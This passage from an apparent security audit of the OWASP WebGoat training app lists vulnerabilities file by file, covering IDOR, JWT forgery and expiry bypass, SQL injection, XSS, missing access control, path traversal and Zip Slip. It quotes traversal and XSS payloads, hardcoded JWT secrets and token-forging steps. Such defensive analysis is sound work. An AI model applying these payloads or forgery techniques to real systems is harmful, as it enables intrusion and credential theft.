- **Explanation**: The `/IDOR/profile/{userId}` endpoint accepts an arbitrary `userId` path variable and returns the target profile (`requestedProfile.profileToMap().toString()`) with no server-side check that the authenticated session user is allowed to view that profile. The only checks present are lesson-logic gates (the session must be "tom" and the requested id must differ from the authenticated id), not authorization. Any authenticated session can request another user's profile by tampering with the `userId` path segment (e.g. `/IDOR/profile/2342388`), exposing that user's profile data — a classic horizontal-privilege/IDOR bypass. The endpoint serves data directly to the caller, so the "secure code" comment's missing horizontal access control check is the actual weakness.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Expired JWT accepted to mint new tokens (expiration check bypassed)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:120`
- **CWE**: CWE-613
- **Evidence**:
```
      try {
        Jwt<Header, Claims> jwt =
            Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        user = (String) jwt.getBody().get("user");
        refreshToken = (String) json.get("refresh_token");
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
```
- **Explanation**: The parser is expected to reject an expired token with `ExpiredJwtException`, but the catch block swallows that failure and still extracts the `user` claim from the expired token and proceeds to issue fresh tokens via `createNewTokens(user)` whenever a valid refresh token is presented. An attacker who holds an expired access token and a valid (single-use) refresh token never gets the expiration enforced — it is effectively bypassed. This violates the intended behavior of the endpoint (rejecting expired tokens) and lets a stale credential be exchanged for current ones, defeating the point of token expiry for authenticated sessions.

### [MEDIUM] Hardcoded credentials and JWT signing key in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The credential used by `/JWT/refresh/login` and the signing key for all issued JWTs are embedded in source. Anyone with access to the repository (or a built artifact, or the source of the training app) can forge valid tokens signed with `JWT_PASSWORD`, bypassing the signing/verification boundary, and log in as the hardcoded user. Secrets must be injected from configuration or a secret manager at runtime.

### [MEDIUM] Refresh-flow tokens never expire / insecure token lifecycle
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69`
- **CWE**: CWE-613
- **Evidence**:
```
      String token =
          Jwts.builder()
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
              .setClaims(claims)
              .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
              .compact();
```
- **Explanation**: The token is built with no `exp` claim and a `iat` set 10 days in the future. Consequently the JWTs never expire, so they remain valid indefinitely for any holder, and the "expired" path in `newToken` is contradictory/unreliable. Combined with the refresh logic, an issued token is effectively a permanent bearer credential; a leaked token cannot be invalidated by time. Tokens should carry an expiration (and a `nbf`/`exp`) that the parser enforces.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

Note: this file is part of WebGoat, an intentionally vulnerable teaching application. The findings below describe the weaknesses as they exist in the code; in any real deployment they would be exploitable.

### [CRITICAL] Hardcoded, low-entropy JWT signing secret

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-798 (Hard-coded Credentials) / CWE-327
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing key is derived from only 5 hardcoded, publicly known words (and is visible in the source). An attacker can enumerate all 5 candidates, sign a token with each, and check whether it parses as a valid JWS. Since the candidates are public, no brute force or guessing is needed — one of them always verifies. This enables full token forgery: signing a JWT with `username=WebGoat` (and the required claims) passes `login()` at line 70, yielding an attacker-controlled success result and impersonation of the target role. In a production deployment this is a trivially exploitable total authentication/authorization bypass.

### [MEDIUM] Insecure pseudorandom number generator for secret selection

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-338 (Use of Cryptographically Weak Random Number Generator)
- **Evidence**:
```java
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is not a CSPRNG; its state is seeded from time and is deterministic/predictable. Secret selection is intended to be random, but the RNG gives no unpredictability guarantees, so the selected key could be inferred/replayed rather than being genuinely random. (In this file it is largely moot because all candidates are hardcoded, but the pattern is a concrete weakness and directly feeds the low-entropy finding above.)

### [LOW] Internal exception details leaked into the response

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
      } catch (Exception e) {
        return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
      }
```
- **Explanation**: The raw exception message (e.g., parse/validation errors, token internals) is returned to the caller. This discloses implementation details that help an attacker refine malformed tokens and probe the parser, and distinguishes failure modes that were not meant to be exposed.

The rest of the file (signature/verification flow with `Jwts.parser().setSigningKey(...).parseClaimsJws(token)`, fixed `HS256` algorithm on both sign and verify, `exp` expiry, claim-presence validation) is sound apart from the weak-key issue above. No injection, XSS, deserialization, SSRF, path traversal, or open redirect issues were found in this file.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret embedded in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The symmetric HS512 key used to sign and verify all access tokens is hardcoded in the source tree and shipped to every client/developer who can read the code. Anyone with access to the repository (or the deployed artifact) can re-sign arbitrary claims — including `admin=true` — without ever going through the login flow, defeating the signature verification in `Jwts.parser().setSigningKey(JWT_PASSWORD).parse(...)`.

### [HIGH] Authorization check based on substring containment of a concatenated user list
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a plain String ("TomJerrySylvester") and `contains()` performs substring matching, not set membership. Any substring — e.g. `user=Tom`, `user=m`, `user=J` — is accepted as a valid user. This is applied identically in the login endpoint (line 111), the views endpoint (line 144) and the vote endpoint (line 180), so an attacker can obtain a signed token for any such substring and gain the non-guest/user view and voting rights without being one of the intended users.

### [HIGH] Forgeable admin claim enables privileged action (reset votes)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202`
- **CWE**: CWE-863
- **Evidence**:
```
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) {
  return failed(this).feedback("jwt-only-admin").build();
} else {
  votes.values().forEach(vote -> vote.reset());
```
- **Explanation**: The only thing gating the privileged `resetVotes` operation is a claim (`admin`) parsed from a token whose signing key is publicly known (see hardcoded `JWT_PASSWORD`). A forged token with `admin=true` passes the `Boolean.valueOf(...)` check and clears all votes. Because the login endpoint always emits `admin="false"`, no legitimate flow can produce a true admin token — the only way to reach this path is to mint one, confirming the access control is security-theater.

### [LOW] Session cookie set without HttpOnly / Secure / SameSite attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The JWT is placed in a plain cookie with no `HttpOnly`, `Secure`, or `SameSite` attributes. Any JavaScript on the page (or any XSS anywhere in the app) can read `access_token` and replay it against the protected endpoints.

### [LOW] Tokens issued without expiration or time-based claims
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
```
- **Explanation**: The issued token carries only `iat` (set to a future date, ~10 days out), `admin`, and `user` — no `exp`/`nbf` restricting validity. Any token minted or stolen remains valid indefinitely (no expiry enforced by the parser either, since the parser does not verify an expiration), so leaked/forged tokens stay usable past any intended lifetime.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via unsanitized JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the untrusted JWT header and concatenated into a SQL statement without parameterization or sanitization. An attacker who can reach the `/JWT/kid/delete` endpoint can submit a JWT whose `kid` header contains arbitrary SQL (e.g. a string-terminating quote plus a UNION-based or stacked payload), causing the query to execute attacker-controlled SQL. At minimum the attacker can enumerate/exfiltrate the `jwt_keys` table (full keys), which undermines the entire signing-key resolution mechanism and allows construction of validly signed tokens. Note that this is the deliberately vulnerable design of the WebGoat "JWT claim misuse" lesson (the endpoint parses tokens before verifying any claim binding), but as written the raw concatenation is a genuine, exploitable injection primitive — the fix, outside of the lesson context, is a parameterized query (`WHERE id = ?` with the kid bound via `PreparedStatement`).

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Hardcoded-style credential written to logs (Base64 is not protection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The admin password is emitted to the application log at INFO level on every bean initialization. Base64 is a reversible encoding, not encryption — any party with read access to the logs (log aggregators, monitoring systems, compromised log pipelines, backup systems) can trivially decode the value with `Base64.getDecoder()` and recover the plaintext password. That password is the exact secret required by `/LogSpoofing/log-bleeding` to authenticate as `Admin`, so the log itself becomes an oracle for stealing the credential and bypassing the challenge/authentication logic. The password should not be written to logs at all (or at minimum not invertibly encoded).

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML/script injection via incompletely filtered, unencoded `username` reflected in the challenge output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
```
- **Explanation**: Only the literal `\n` is rewritten and only the exact substrings `<p>` and `<div>` are rejected. Other tags/attributes (`<script>`, `<img src=x onerror=...>`, `<svg onload=...>`, case variants/whitespace such as `<P>`, `<img />`) and the `\r`/`\r\n`/other control characters survive, and the cleaned `username` is echoed back through `output(username)` (see lines 25, 32, 34). If the challenge output is rendered into the page (as WebGoat's assignment result is), an attacker can submit a username carrying active markup to execute script in the page — the blacklist is trivially bypassed. The "fix"/sanitization is a naive denylist, not an encode step, so it does not reliably neutralize markup or control characters.

### [LOW] Broken success-check logic: any `admin` without `<br/>` reports success
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:31`
- **CWE**: CWE-863
- **Evidence**:
```
if (username.indexOf("<br/>") < username.indexOf("admin")) {
```
- **Explanation**: `String.indexOf` returns -1 when a substring is absent. A username such as `admin` (no `\n` injected) contains `admin` but never `<br/>`, so `indexOf("<br/>")` is -1 and `indexOf("admin")` is 0; `-1 < 0` is true, so the endpoint returns `success(...)` without any newline/spoofing at all. The check therefore cannot distinguish a real log-injection attack from a plain "admin" string, defeating the intended precondition/verification.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password verification hash built on a static, predictable, short salt with fast SHA-256
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:35`
- **CWE**: CWE-916
- **Evidence**:
```java
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are stored/checked using raw SHA-256 with a static, hardcoded (or short, predictable) salt and no key-stretching KDF (bcrypt/scrypt/Argon2). SHA-256 is extremely fast, and because the same salt is used for all users, an attacker who obtains the hash (and the salt, which the comment itself flags as "static & too predictable") can mass-crack many user passwords offline at very high speed via dictionary/rainbow-table attacks, defeating the point of salting.

### [MEDIUM] User password hash exposed through a public getter
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:12`
- **CWE**: CWE-200
- **Evidence**:
```java
@Getter
public class DisplayUser {
  private final String username;
  private final boolean admin;
  private String userHash;
```
- **Explanation**: The Lombok `@Getter` exposes `getUserHash()` unconditionally. Any code path that renders or serializes a `DisplayUser` hands the (SHA-256, static-salt) verifier to its consumer, which — combined with the fast, static-salted hash — enables direct offline brute-force of the underlying password. A password verifier should never be surfaced as a display attribute; it should stay server-side.

Note: this repository is WebGoat, an intentionally vulnerable training application, and the in-code comment acknowledges the weak salt. These are still real, concrete weaknesses in the code as shown.

_No other issues._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user listing endpoints (disclosure of all user accounts)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-284
- **Evidence**:
```
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {
    ...
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    ...
    model.addObject("allUsers", displayUsers);
```
```
  @GetMapping(path = {"access-control/users"}, consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: Both the HTML view and the JSON API return every user in the system with no authentication or role check (contrast with `usersFixed`, which does check `isAdmin()`). Any anonymous client can enumerate all accounts via `GET /access-control/users` and harvest the user data exposed by `DisplayUser` (including password-derived values), enabling credential attacks and further misuse.

### [HIGH] Missing authorization on user creation (unauthenticated account creation, incl. admin)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-284
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } ...
  }
```
- **Explanation**: The POST handler is reachable without any login/role check and is bound to both the vulnerable and the supposedly "fixed" (`users-admin-fix`) path. An unauthenticated attacker can create arbitrary users — including an admin-flagged account — by POSTing a `User` JSON body, granting full administrative access or persistence of an attacker-controlled account. The `users-admin-fix` path is no more protected, so the intended fix provides no protection for this function.

### [MEDIUM] Mass assignment of the entire `User` object from the request body
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-915
- **Evidence**:
```
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
```
- **Explanation**: The raw `User` object is deserialized from the request and saved without validation or allow-listing of fields. Because the class is a JPA-backed entity, the client controls all persistable fields (including privileged flags such as the admin role), so mass assignment can be used to self-elevate to an administrator or set arbitrary fields on the stored user.

### [LOW] Password-derived values exposed using a hard-coded "simple" salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:57`
- **CWE**: CWE-916
- **Evidence**:
```
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
```
- **Explanation**: Every served user is rendered with `PASSWORD_SALT_SIMPLE` (a static/weak salt) rather than the admin-grade salt used by the fixed endpoint. The exposed representation is not protected by any per-user random salt, so anyone using the unauthenticated JSON endpoint receives password-derived values that are trivially reversible/brute-forceable, undermining the stored credential scheme.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [LOW] Unvalidated redirect (open redirect) in `/OpenRedirect/realRedirect`
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring view name `redirect:<url>` with no validation, meaning the endpoint will issue a redirect to any attacker-supplied target (absolute or relative URLs). In a production application this enables phishing/OAuth-confusion attacks where an attacker tricks a user into clicking a benign-looking link that 302s to an attacker-controlled domain.

Important context: this file is a deliberately vulnerable teaching lesson in OWASP WebGoat — the "Intentionally vulnerable" comment and the separate "real 302 redirect for experimentation" endpoint confirm this is by design, not a defect. The vulnerability is not exploitable in a real-world attack against WebGoat itself (it runs as a local training fixture), and "fixing" it would defeat the lesson's purpose. It should not be ported into or copied into production code, and no remediation is appropriate for this training repository. If this code were ever carried into a deployed service, the fix would be strict allow-list validation of the target origin (e.g., only same-host, `https`) before constructing the redirect.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

Note: this file is part of OWASP WebGoat, a deliberately vulnerable training application, so the "lessons" here are intentionally insecure — but the code-level flaws are still real, exploitable defects worth documenting.

### [HIGH] Path traversal in profile upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is used as the target filename (or relative path) verbatim. A caller can supply values such as `../../WEB-INF/config.xml` or an absolute path, causing `new File(uploadDirectory, fullName)` to resolve outside `uploadDirectory` (e.g., into WebGoat's webapp root). The attacker then overwrites/creates an arbitrary file with the attacker-controlled multipart content — arbitrary file write with no extension/type/size validation (the subsequent `isExtension` check only happens at read time and is bypassed by the wrong-file bug below).

### [HIGH] Path traversal in directory cleanup allows arbitrary directory deletion
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
```
- **Explanation**: `username` is concatenated into the path without normalization or allowlist checks. A username containing `../` (or a relative-path segment) causes `uploadDirectory` to resolve outside `/PathTraversal/`; `FileSystemUtils.deleteRecursively` then recursively deletes that directory and its contents. This enables deletion of application files/config/data, irreparably corrupting the deployment.

### [HIGH] Path traversal in profile picture retrieval allows arbitrary file read
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22 (with CWE-200 exposure)
- **Evidence**:
```
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();

if (profileDirectoryFiles != null && profileDirectoryFiles.length > 0) {
  return Arrays.stream(profileDirectoryFiles)
      .filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
      .findFirst()
      .map(
          file -> {
            try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The same unsanitized `username` path is used to `listFiles()` an attacker-influenced directory. When a traversal username resolves to an arbitrary readable directory, its first entry is read and returned as base64 in the `image/jpeg` body — an arbitrary file disclosure (config files, source, credentials). Two contributing bugs: the `.filter(...)` selects the first image-typed file but the `.map` ignores that selection and opens `profileDirectoryFiles[0]` unconditionally, meaning any file type in the directory is served, regardless of the extension gate.

### [MEDIUM] Unbounded request-body buffering leading to memory-exhaustion DoS
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:53`
- **CWE**: CWE-400
- **Evidence**:
```
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The entire multipart body is materialized via `getBytes()` (and later read as a byte array again at line 113) with no size limit enforced anywhere in the endpoint. A single request can exhaust heap memory and take down the application. (The `isEmpty()` check only rejects empty files, not large ones.)

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insufficient path sanitization in profile upload fix
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The “fix” only removes the literal `../` substring and does not normalize paths, reject absolute paths, or handle platform separators. Input such as `....//foo` is rewritten to `../foo`, and Windows-style `..\` or absolute paths such as `/etc/passwd` are not removed. If `ProfileUploadBase.execute` builds the destination path from this `fullName`, an attacker can escape the intended directory and write/overwrite files outside the profile area.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via percent-encoded query parameter bypassing the raw-query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```java
  var queryParams = request.getQueryString();
  if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
    return ResponseEntity.badRequest()
        .body("Illegal characters are not allowed in the query params");
  }
  try {
    var id = request.getParameter("id");
    var catPicture =
        new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the raw, still-percent-encoded query string, but `request.getParameter("id")` decodes it (`%2e%2e%2f...` → `../../...`) before the file is constructed. An attacker sends e.g. `GET /PathTraversal/random-picture?id=..%2F..%2Fpath-traversal-secret`: the raw query string contains no literal `..` or `/`, so it passes the check; after decoding, `id` is `../../path-traversal-secret` and the `+ ".jpg"` suffix yields a path outside the intended `cats` directory. The resolved file is then served back (either via the secret branch at lines 103–107 or the base64 branch at lines 108–113). Effect: arbitrary file disclosure of any `*.jpg` file the process can read (e.g. the planted `path-traversal-secret.jpg` and other files outside the intended directory). On Windows a backslash variant (`id=..%5c..%5cpath-traversal-secret`, since `\` is neither checked nor encoded) provides the same traversal.

### [MEDIUM] Arbitrary directory-listing disclosure in the not-found branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-548
- **Evidence**:
```java
        return ResponseEntity.status(HttpStatus.NOT_FOUND)
            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
            .body(
                StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                    .getBytes());
```
- **Explanation**: When the resolved picture does not exist, the handler returns a comma-delimited listing of every entry in the target file's parent directory in the response body. Combined with the traversal above (e.g. `id=..%2F..%2Fnonexistent`), an attacker causes the endpoint to read and return the directory listing of an attacker-chosen location (e.g. the webGoat home directory), leaking file names and directory structure. Even without traversal it discloses the contents of the target `.jpg`'s parent directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

Note: this file is a WebGoat course lesson that intentionally demonstrates a vulnerability; the findings below still describe the defects in the code as written.

### [HIGH] Zip Slip — unsanitized entry names in ZIP archive extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipFile zip = new ZipFile(uploadedZipFile.toFile());
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: `e.getName()` is taken from the uploaded archive without any normalization/validation. An attacker crafts a `.zip` whose entries contain `../` (e.g. `../../target-dir/payload`). `new File(tmpZipDirectory.toFile(), "../../...")` is resolved relative to the temp directory, so `Files.copy(...)` writes the attacker-controlled bytes outside the extraction directory, into any existing directory writable by the application process. This yields arbitrary file overwrite/planting (e.g. overwriting configuration, profile data, or executable artifacts), i.e. a path-traversal abuse of a file-write primitive.

### [HIGH] Path traversal via unsanitized client-supplied `getOriginalFilename()`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The only check on the filename is `endsWith(".zip")` (line 58), which accepts values such as `../../tmp/attacker.zip` or an absolute path like `/tmp/attacker.zip`. `Path.resolve()` with a traversal or absolute path escapes the temp directory (absolute paths replace the base), so `FileCopyUtils.copy(...)` writes attacker-controlled bytes to an attacker-influenced location, and the following `new ZipFile(uploadedZipFile.toFile())` reads back from that location. This is an arbitrary file-write/overwrite primitive reachable from the upload request.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forgeable authentication cookie — decoded but never authenticated
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-294
- **Evidence**:
```
    private AttackResult cookieLoginFlow(String cookieValue) {
      String cookieUsername;
      try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
      } catch (Exception e) {
        // for providing some instructive guidance, we won't return 4xx error here
        return failed(this).output(e.getMessage()).build();
      }
      if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
        }
```
- **Explanation**: The authentication cookie carries only a reversibly-encoded username and is trusted after decoding — there is no signature, HMAC, server-side session id, or other integrity check binding the cookie to a previously-authenticated client. Anyone who can write the `spoof_auth` cookie can base-encode an arbitrary known username (e.g. `tom` or `admin`) and present it, bypassing credential verification entirely and logging in as that user (the `tom` path returns `success`). This is authentication-bypass-by-spoofing: the client-supplied value is the sole proof of identity.

### [MEDIUM] Hard-coded credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798
- **Evidence**:
```
    private static final Map<String, String> users =
        Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Working credentials for `webgoat`, `admin`, and `tom` are embedded in source code. Anyone with read access to the repository (or the built artifact) obtains valid credentials, including an admin account — and with this class's flawed cookie scheme they can also replay/forge around the password check. Secrets must be supplied via configuration/secret store, not committed in source.

### [LOW] Auth cookie set without HttpOnly / SameSite
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:76`
- **CWE**: CWE-1004
- **Evidence**:
```
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The credential-bearing cookie is hardened with `Secure` but is never given `HttpOnly` (or a `SameSite` policy). A non-HttpOnly cookie is readable from JavaScript, so any XSS in the application can exfiltrate the auth cookie; and the absence of `SameSite` leaves the cookie exposed in cross-site contexts. It should be marked `HttpOnly` and given an explicit `SameSite` directive.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible encoding used as a substitute for authenticated encryption on security-sensitive cookie data
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327
- **Evidence**:
```
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The "encryption" consists only of lowercase folding, a random 10-letter suffix, string reversal, hex and Base64 — all fully reversible transforms with no key material, no HMAC/signature, and no check that the decoded value was produced by the server. The `Salad`/suffix is not a secret verifiable in a way an attacker cannot bypass: anyone with the source (WebGoat lessons are shipped as knowable material) can decode, parse, and re-encode arbitrary values, so a client can mint a fully valid encoded cookie indistinguishable from a server-issued one. Because the value is trusted after `decode()` with no integrity verification, an attacker can replace an identity/role cookie with a forged/modified one (e.g., privilege/role change or impersonation) — the spoofing this lesson is built around. This is encoding/obfuscation, not confidentiality or authenticity; it must not be used to protect credentials, principals, or authorization state.

### [LOW] Unvalidated length before substring and unchecked decode inputs can throw on attacker-controlled data
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-248
- **Evidence**:
```
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
```
